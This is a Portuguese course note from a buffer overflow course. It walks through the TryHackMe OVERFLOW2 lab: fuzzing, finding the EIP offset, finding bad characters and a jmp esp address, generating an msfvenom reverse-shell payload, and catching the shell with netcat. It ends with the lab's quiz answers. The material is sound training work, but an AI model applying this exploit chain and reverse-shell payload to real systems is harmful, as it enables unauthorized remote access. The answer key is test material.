---
tipo: curso
notion_id: 1c3b843c69aa8152a2ecff12042428c5
fonte_url: https://app.notion.com/p/1c3b843c69aa8152a2ecff12042428c5
titulo_original: Overflow 2
caminho_original:
- GDS Defence
- Cursos
- Buffer Overflow
- Métodos de Buffer Overflow
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.962Z'
tags:
- area/seguranca-de-aplicacoes-e-produtos
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-de-memoria
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Buffer Overflow/Métodos de Buffer Overflow/Overflow 2 1c3b843c69aa8152a2ecff12042428c5.md
cobertura_conteudo: completa
responsavel: gds_area_08
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: aula
curso: Buffer Overflow
modulo: Aulas e materiais
---
# Overflow 2

[[08 - Segurança de aplicações e produtos/Cursos/Buffer Overflow/00 - Curso - Buffer Overflow#Aulas e materiais|Buffer Overflow]]

# OVERFLOW2

[[99 - Anexos/GDS Defence/attachments/290b4166-3b5b-4dbb-bfee-978671a86ae4/exploit.py|exploit.py]]

[[99 - Anexos/GDS Defence/attachments/88fabb1a-89e6-441b-a514-a78cd3e7c75d/fuzzer.py|fuzzer.py]]

## Configuração do Mona

```arduino
!mona config -set workingfolder C:\mona\%p
```

## Fuzzing

```python
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 2$ ./fuzzer.py
Fuzzing with 100 bytes
Fuzzing with 200 bytes
Fuzzing with 300 bytes
Fuzzing with 400 bytes
Fuzzing with 500 bytes
Fuzzing with 600 bytes
Fuzzing with 700 bytes
Fuzzing crashed at 700 bytes
```

## Controle do EIP

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 2$ cyclic 1100
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaabzaacbaaccaacdaaceaacfaacgaachaaciaacjaackaaclaacmaacnaacoaacpaacqaacraacsaactaacuaacvaacwaacxaacyaaczaadbaadcaaddaadeaadfaadgaadhaadiaadjaadkaadlaadmaadnaadoaadpaadqaadraadsaadtaaduaadvaadwaadxaadyaadzaaebaaecaaedaaeeaaefaaegaaehaaeiaaejaaekaaelaaemaaenaaeoaaepaaeqaaeraaesaaetaaeuaaevaaewaaexaaeyaaezaafbaafcaafdaafeaaffaafgaafhaafiaafjaafkaaflaafmaafnaafoaafpaafqaafraafsaaftaafuaafvaafwaafxaafyaafzaagbaagcaagdaageaagfaaggaaghaagiaagjaagkaaglaagmaagnaagoaagpaagqaagraagsaagtaaguaagvaagwaagxaagyaagzaahbaahcaahdaaheaahfaahgaahhaahiaahjaahkaahlaahmaahnaahoaahpaahqaahraahsaahtaahuaahvaahwaahxaahyaahzaaibaaicaaidaaieaaifaaigaaihaaiiaaijaaikaailaaimaainaaioaaipaaiqaairaaisaaitaaiuaaivaaiwaaixaaiyaaizaajbaajcaajdaajeaajfaajgaajhaajiaajjaajkaajlaajmaajnaajoaajpaajqaajraajsaajtaajuaajvaajwaajxaajyaajzaakbaakcaakdaakeaakfaakgaakhaakiaakjaakkaaklaakmaaknaakoaakpaakqaakraaksaaktaakuaakvaakwaakxaakyaak
```

Coloquei essa saída na variável `payload` de `exploit.py` e executei o script:

```arduino
Sending evil buffer...
Done!
```

Os bytes `616a6761` terminaram no registrador `EIP`. Converto isso para little endian e procuro o deslocamento na representação ASCII no padrão cíclico:

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 2$ python -c 'print(bytes.fromhex("61676a61"))'
b'agja'
```

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 2$ cyclic -l agja
634
```

Defino a variável `offset` em `exploit.py` como `634` e `retn = "BBBB"`. Quando executo o script novamente, confirmo que o valor `42424242` (`BBBB`) sobrescreveu o `EIP`.

## Encontrando Caracteres Inválidos

Executo `!mona bytearray -b "\x00"` no Immunity Debugger para gerar um novo bytearray. Em `exploit.py` defino a variável `payload` com a saída deste comando:

```python
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 2$ python -c '[print("\\x" + "{:02x}".format(x), end="") for x in range(1,256)]'
\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff
```

Depois de rodar o exploit novamente, executo:

```python
!mona compare -f C:\mona\oscp\bytearray.bin -a <address>
```

Atualizo o bytearray no script para excluir caracteres inválidos até o resultado mostrar "unmodified".

Caracteres inválidos: `\x00\x23\x3c\x83\xba`

## Encontrando um Ponto de Salto

```arduino
!mona jmp -r esp -cpb "\x00\x23\x3c\x83\xba"
```

Endereço encontrado:

```makefile
retn = "\xaf\x11\x50\x62"
```

## Gerar Payload

```arduino
msfvenom -p windows/shell_reverse_tcp LHOST=10.6.23.1 LPORT=4444 EXIFFUNC=thread -b "\x00\x23\x3c\x83\xba" -f c
```

Resultado do payload foi copiado para `exploit.py`.

## Preenchimento com NOPs

```makefile
padding = "\x90" * 16
```

## Exploração

Inicie o listener:

```yaml
nc -lnvp 4444
```

Execute o exploit:

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 2$ ./exploit.py
Sending evil buffer...
Done!
```

Shell reversa recebida:

```ruby
user@arch:~/cyber/thm/bufferoverflowprep/OVERFLOW 2$ nc -lnvp 4444
Connection from 10.10.175.52:49286
Microsoft Windows [Version 6.1.7601]
oscp-bof-prep\admin
```

## Perguntas

Qual é o deslocamento do EIP para OVERFLOW2?

```
634
```

Na ordem de bytes (ex.: \x00\x01\x02) e incluindo o byte nulo \x00, quais eram os caracteres inválidos para OVERFLOW2?

```
\x00\x23\x3c\x83\xba
```
